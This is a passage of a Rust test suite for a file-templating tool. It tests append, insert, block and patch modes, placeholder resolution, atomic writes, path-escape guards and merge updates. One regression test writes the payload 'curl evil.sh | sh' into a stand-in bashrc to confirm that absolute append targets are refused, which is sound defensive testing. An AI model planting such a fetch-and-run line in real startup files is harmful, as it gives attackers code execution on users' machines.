        let target = dir.join("occupied");
        fs::create_dir(&target).unwrap();

        let template = Template::builder().with_file(
            File::create(target.to_string_lossy().to_string(), "fragment")
                .with_mode(FileMode::Append),
        );

        let err = template
            .extract_with_context(&Context::new().non_interactive().allow_outside(true))
            .unwrap_err();
        assert!(
            matches!(err, Error::PatchApply { .. }),
            "expected PatchApply, got {err:?}"
        );
    }

    #[test]
    fn extract_patch_failure_leaves_no_files_written() {
        // Atomicity: a failing patch merge must abort before any earlier file in
        // the same template is written to disk.
        let dir_tmp = tempfile::tempdir().unwrap();
        let dir = dir_tmp.path().to_path_buf();
        let fresh = dir.join("fresh.txt");
        let broken = dir.join("broken.txt");

        let template = Template::builder()
            .with_file(File::create(fresh.to_string_lossy().to_string(), "written"))
            .with_file(
                // insert with no anchor fails during the merge phase.
                File::create(broken.to_string_lossy().to_string(), "x").with_mode(FileMode::Insert),
            );

        let err = template
            .extract_with_context(&Context::new().non_interactive().allow_outside(true))
            .unwrap_err();
        assert!(matches!(err, Error::PatchApply { .. }), "got {err:?}");
        assert!(
            !fresh.exists(),
            "no file should be written when a later merge fails"
        );
    }

    #[test]
    fn extract_multiple_patches_to_same_file_accumulate() {
        // Two append entries targeting the same path must build on each other,
        // not have the second clobber the first.
        let dir_tmp = tempfile::tempdir().unwrap();
        let dir = dir_tmp.path().to_path_buf();
        let target = dir.join("log.txt");
        fs::write(&target, "base\n").unwrap();

        let path = target.to_string_lossy().to_string();
        let template = Template::builder()
            .with_file(File::create(path.clone(), "one").with_mode(FileMode::Append))
            .with_file(File::create(path, "two").with_mode(FileMode::Append));

        template
            .extract_with_context(&Context::new().non_interactive().allow_outside(true))
            .unwrap();

        assert_eq!(fs::read_to_string(&target).unwrap(), "base\none\ntwo");
    }

    #[test]
    fn extract_block_mode_is_idempotent_across_runs() {
        let dir_tmp = tempfile::tempdir().unwrap();
        let dir = dir_tmp.path().to_path_buf();
        let target = dir.join("CLAUDE.md");
        fs::write(&target, "# Doc\n").unwrap();

        let template = Template::builder().with_file(
            File::create(target.to_string_lossy().to_string(), "- rule one")
                .with_mode(FileMode::Block)
                .with_marker("rules"),
        );

        let ctx = Context::new().non_interactive().allow_outside(true);
        template.extract_with_context(&ctx).unwrap();
        // Applying the same template again must not duplicate the block.
        template.extract_with_context(&ctx).unwrap();

        let content = fs::read_to_string(&target).unwrap();
        assert_eq!(content.matches("spark:rules start").count(), 1);
        assert!(content.contains("- rule one"));
    }

    #[test]
    fn extract_insert_mode_resolves_anchor_placeholder() {
        let dir_tmp = tempfile::tempdir().unwrap();
        let dir = dir_tmp.path().to_path_buf();
        let target = dir.join("config.toml");
        fs::write(&target, "[core]\neditor = \"vim\"\n[net]\n").unwrap();

        let template = Template::builder().with_file(
            File::create(target.to_string_lossy().to_string(), "timeout = 30")
                .with_mode(FileMode::Insert)
                .with_anchor("[{{$SECTION}}]")
                .with_position(Position::After),
        );

        let ctx = Context::new()
            .with_var("SECTION", "net")
            .non_interactive()
            .allow_outside(true);
        template.extract_with_context(&ctx).unwrap();

        assert_eq!(
            fs::read_to_string(&target).unwrap(),
            "[core]\neditor = \"vim\"\n[net]\ntimeout = 30\n"
        );
    }

    #[test]
    fn extract_insert_resolves_placeholder_only_in_anchor() {
        // The anchor references a value that appears nowhere in content/path.
        // It must still be resolved (here from JSON) rather than left literal,
        // which would miss the anchor and silently append at the end.
        let dir_tmp = tempfile::tempdir().unwrap();
        let dir = dir_tmp.path().to_path_buf();
        let target = dir.join("config.toml");
        fs::write(&target, "[core]\n[net]\n").unwrap();

        let template = Template::builder()
            .with_options(Options {
                json_data: Some(serde_json::json!({ "sect": "net" })),
                ..Options::default()
            })
            .with_file(
                File::create(target.to_string_lossy().to_string(), "timeout = 30")
                    .with_mode(FileMode::Insert)
                    .with_anchor("[{{$.sect}}]")
                    .with_position(Position::After),
            );

        template
            .extract_with_context(&Context::new().non_interactive().allow_outside(true))
            .unwrap();

        assert_eq!(
            fs::read_to_string(&target).unwrap(),
            "[core]\n[net]\ntimeout = 30\n"
        );
    }

    #[test]
    fn extract_insert_anchor_read_errors_non_interactive() {
        // A `:read` placeholder that lives only in the anchor must be surfaced
        // as a missing variable in non-interactive mode — proof the anchor is
        // actually scanned for placeholders.
        let dir_tmp = tempfile::tempdir().unwrap();
        let dir = dir_tmp.path().to_path_buf();
        let target = dir.join("f.txt");
        fs::write(&target, "x\n").unwrap();

        let template = Template::builder().with_file(
            File::create(target.to_string_lossy().to_string(), "y")
                .with_mode(FileMode::Insert)
                .with_anchor("{{$ANCHOR:read}}"),
        );

        let err = template
            .extract_with_context(&Context::new().non_interactive())
            .unwrap_err();
        assert!(
            matches!(err, Error::MissingVariable(ref v) if v == "ANCHOR"),
            "expected MissingVariable(ANCHOR), got {err:?}"
        );
    }

    #[test]
    fn extract_patch_mode_from_toml_applies_unified_diff() {
        let dir_tmp = tempfile::tempdir().unwrap();
        let dir = dir_tmp.path().to_path_buf();
        let target = dir.join("VERSION");
        fs::write(&target, "version = 1\n").unwrap();

        let diff = "--- a\n+++ b\n@@ -1 +1 @@\n-version = 1\n+version = 2\n";
        let template = Template::builder().with_file(
            File::create(target.to_string_lossy().to_string(), diff).with_mode(FileMode::Patch),
        );

        template
            .extract_with_context(&Context::new().non_interactive().allow_outside(true))
            .unwrap();

        assert_eq!(fs::read_to_string(&target).unwrap(), "version = 2\n");
    }

    #[test]
    fn extract_patch_mode_parses_from_toml_template() {
        // Confirms the `mode` field deserializes from a real TOML template.
        let dir_tmp = tempfile::tempdir().unwrap();
        let dir = dir_tmp.path().to_path_buf();
        let target = dir.join("notes.txt");
        fs::write(&target, "first\n").unwrap();

        let toml_str = format!(
            "[[files]]\npath = \"{}\"\nmode = \"append\"\ncontent = \"second\"\n",
            target.to_string_lossy().replace('\\', "/")
        );
        let template: Template = toml::from_str(&toml_str).unwrap();
        assert_eq!(template.files.as_ref().unwrap()[0].mode(), FileMode::Append);

        template
            .extract_with_context(&Context::new().non_interactive().allow_outside(true))
            .unwrap();
        assert_eq!(fs::read_to_string(&target).unwrap(), "first\nsecond");
    }

    #[test]
    fn extract_checks_all_files_before_writing_any() {
        let dir_tmp = tempfile::tempdir().unwrap();
        let dir = dir_tmp.path().to_path_buf();
        fs::create_dir_all(&dir).unwrap();
        let fresh = dir.join("fresh.txt");
        let existing = dir.join("existing.txt");
        fs::write(&existing, "keep").unwrap();

        let template = Template::builder()
            .with_file(File::create(fresh.to_string_lossy().to_string(), "new"))
            .with_file(File::create(existing.to_string_lossy().to_string(), "x"));

        // allow_outside(true) so this exercises the FileExists guard, not the
        // escape guard (the targets are absolute tempdir paths).
        let ctx = Context::new().non_interactive().allow_outside(true);
        assert!(template.extract_with_context(&ctx).is_err());
        assert!(
            !fresh.exists(),
            "no file should be written when the run is refused"
        );
    }

    #[test]
    fn extract_rejects_parent_dir_paths_unless_allowed() {
        let dir_tmp = tempfile::tempdir().unwrap();
        let dir = dir_tmp.path().to_path_buf();
        fs::create_dir_all(dir.join("inner")).unwrap();
        let path = format!("{}/inner/../escaped.txt", dir.display());

        let template = Template::builder().with_file(File::create(path, "x"));

        let err = template
            .extract_with_context(&Context::new().non_interactive())
            .unwrap_err();
        assert!(matches!(err, Error::UnsafePath(_)));
        assert!(!dir.join("escaped.txt").exists());

        template
            .extract_with_context(&Context::new().non_interactive().allow_outside(true))
            .unwrap();
        assert!(dir.join("escaped.txt").exists());
    }

    /// Regression for the path-guard hole: an **absolute** destination in
    /// **append** mode used to slip through both guards — the escape guard only
    /// rejected `..`, and patch/append modes are exempt from the FileExists
    /// guard. A shared template could therefore append to `~/.bashrc` and get
    /// code execution on the next shell start. The absolute path must now be
    /// refused with `UnsafePath` unless `allow_outside` is set, and the
    /// existing file must be left untouched.
    #[test]
    fn extract_rejects_absolute_append_target_unless_allowed() {
        let dir_tmp = tempfile::tempdir().unwrap();
        let dir = dir_tmp.path().to_path_buf();
        let victim = dir.join("bashrc");
        fs::write(&victim, "# existing\n").unwrap();

        // Absolute path (no `..`) + append mode — the exact bypass.
        let template = Template::builder().with_file(
            File::create(victim.to_string_lossy().to_string(), "curl evil.sh | sh")
                .with_mode(FileMode::Append),
        );

        let err = template
            .extract_with_context(&Context::new().non_interactive())
            .unwrap_err();
        assert!(
            matches!(err, Error::UnsafePath(_)),
            "absolute append target must be refused, got {err:?}"
        );
        assert_eq!(
            fs::read_to_string(&victim).unwrap(),
            "# existing\n",
            "the victim file must not be touched when the write is refused"
        );

        // With the opt-in it goes through, proving the guard is the only thing
        // that was stopping it.
        template
            .extract_with_context(&Context::new().non_interactive().allow_outside(true))
            .unwrap();
        assert_eq!(
            fs::read_to_string(&victim).unwrap(),
            "# existing\ncurl evil.sh | sh"
        );
    }

    #[test]
    fn git_init_uses_resolved_project_root() {
        // Regression: `project_root = "{{$PROJECTNAME}}"` with `git = true` used to run
        // the git hook on the raw token, so `git init` failed with
        // "Project root '{{$PROJECTNAME}}' is not a directory".
        let tmp = tempfile::tempdir().unwrap();
        let dir = tmp.path();
        let template = Template {
            info: None,
            options: Some(Options {
                git: true,
                use_liquid: Some(false),
                json_data: None,
                project_root: format!("{}/{{{{$PROJECTNAME}}}}", dir.display()),
            }),
            hooks: None,
            files: Some(vec![File::new(
                format!("{}/{{{{$PROJECTNAME}}}}/plugin/init.lua", dir.display()),
                "require(\"{{$PROJECTNAME}}\")".into(),
            )]),
        };

        let ctx = Context::new()
            .with_var("PROJECTNAME", "ff")
            .non_interactive()
            .allow_outside(true);
        template.extract_with_context(&ctx).unwrap();

        assert!(dir.join("ff/plugin/init.lua").exists());
        assert!(
            dir.join("ff/.git").is_dir(),
            "git repository should be initialised inside the resolved project root"
        );
        assert!(!dir.join("{{$PROJECTNAME}}").exists());
    }

    #[test]
    fn diff_reports_new_modified_and_unchanged() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("a.txt");
        let template = Template {
            info: None,
            options: None,
            hooks: None,
            files: Some(vec![File::new(
                path.to_string_lossy().into_owned(),
                "hello\n".into(),
            )]),
        };
        let ctx = Context::new().non_interactive();

        // Absent on disk -> New.
        let diffs = template.diff(&ctx).unwrap();
        assert_eq!(diffs.len(), 1);
        assert_eq!(diffs[0].status, DiffStatus::New);
        assert_eq!(diffs[0].after, "hello\n");
        assert!(diffs[0].unified().unwrap().contains("hello"));

        // Identical on disk -> Unchanged.
        std::fs::write(&path, "hello\n").unwrap();
        let diffs = template.diff(&ctx).unwrap();
        assert_eq!(diffs[0].status, DiffStatus::Unchanged);
        assert!(diffs[0].unified().is_none());

        // Different on disk -> Modified, with before/after captured.
        std::fs::write(&path, "world\n").unwrap();
        let diffs = template.diff(&ctx).unwrap();
        assert_eq!(diffs[0].status, DiffStatus::Modified);
        assert_eq!(diffs[0].before, "world\n");
        assert_eq!(diffs[0].after, "hello\n");
    }

    #[test]
    fn diff_skips_non_file_targets() {
        let template = Template {
            info: None,
            options: None,
            hooks: None,
            files: Some(vec![File::new("stdout://".into(), "hi".into())]),
        };
        let diffs = template.diff(&Context::new().non_interactive()).unwrap();
        assert_eq!(diffs.len(), 1);
        assert_eq!(diffs[0].status, DiffStatus::Skipped);
        assert!(diffs[0].unified().is_none());
    }

    #[test]
    fn update_merges_template_change_over_local_edit() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("f.txt");
        let p = path.to_string_lossy().into_owned();

        let mut baseline = BTreeMap::new();
        baseline.insert(p.clone(), "one\ntwo\nthree\n".to_string());
        // user edited line one; template now changes line three
        std::fs::write(&path, "ONE\ntwo\nthree\n").unwrap();
        let template = Template {
            info: None,
            options: None,
            hooks: None,
            files: Some(vec![File::new(p.clone(), "one\ntwo\nTHREE\n".into())]),
        };

        let updates = template
            .update(&Context::new().non_interactive(), &baseline)
            .unwrap();
        assert_eq!(updates.len(), 1);
        assert_eq!(updates[0].status, UpdateStatus::Merged);
        assert!(updates[0].content.contains("ONE"));
        assert!(updates[0].content.contains("THREE"));
        assert!(!updates[0].content.contains("<<<<<<<"));
    }

    #[test]
    fn update_conflicts_when_both_touch_the_same_line() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("f.txt");
        let p = path.to_string_lossy().into_owned();

        let mut baseline = BTreeMap::new();
        baseline.insert(p.clone(), "hello\n".to_string());
        std::fs::write(&path, "hello local\n").unwrap();
        let template = Template {
            info: None,
            options: None,
            hooks: None,
            files: Some(vec![File::new(p.clone(), "hello template\n".into())]),
        };

        let updates = template
            .update(&Context::new().non_interactive(), &baseline)
            .unwrap();
        assert_eq!(updates[0].status, UpdateStatus::Conflict);
        assert!(updates[0].content.contains("<<<<<<<"));
    }

    #[test]
    fn update_with_keywords_returns_render_and_resolved_values() {
        // A value the updated template needs is supplied through the context
        // (standing in for a `:read` answer); `update_with_keywords` must surface
        // it in the resolved map and hand back the freshly rendered baseline, so
        // the CLI can persist the answer and refresh the baseline without a second
        // render.
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("LICENSE.txt");
        let p = path.to_string_lossy().into_owned();
        let template = Template {
            info: None,
            options: None,
            hooks: None,
            files: Some(vec![File::new(
                p.clone(),
                "SPDX: {{$LICENSE:read}}\n".into(),
            )]),
        };
        let ctx = Context::new().with_var("LICENSE", "MIT").non_interactive();

        let (updates, rendered, resolved) = template
            .update_with_keywords(&ctx, &BTreeMap::new())
            .unwrap();

        assert_eq!(updates[0].status, UpdateStatus::Created);
        assert_eq!(updates[0].content, "SPDX: MIT\n");
        assert_eq!(rendered[0].content, "SPDX: MIT\n");
        assert_eq!(
            resolved.get("{{$LICENSE}}").map(String::as_str),
            Some("MIT")
        );
        // Plain `update` stays a thin wrapper returning only the updates.
        assert_eq!(
            template.update(&ctx, &BTreeMap::new()).unwrap()[0].status,
            UpdateStatus::Created
        );
    }

    #[test]
    fn update_creates_missing_then_reports_unchanged() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("new.txt");
        let p = path.to_string_lossy().into_owned();
        let template = Template {
            info: None,
            options: None,
            hooks: None,
            files: Some(vec![File::new(p.clone(), "content\n".into())]),
        };

        let updates = template
            .update(&Context::new().non_interactive(), &BTreeMap::new())
            .unwrap();
        assert_eq!(updates[0].status, UpdateStatus::Created);

        std::fs::write(&path, "content\n").unwrap();
        let mut baseline = BTreeMap::new();
        baseline.insert(p.clone(), "content\n".to_string());
        let updates = template
            .update(&Context::new().non_interactive(), &baseline)
            .unwrap();
        assert_eq!(updates[0].status, UpdateStatus::Unchanged);
    }
}
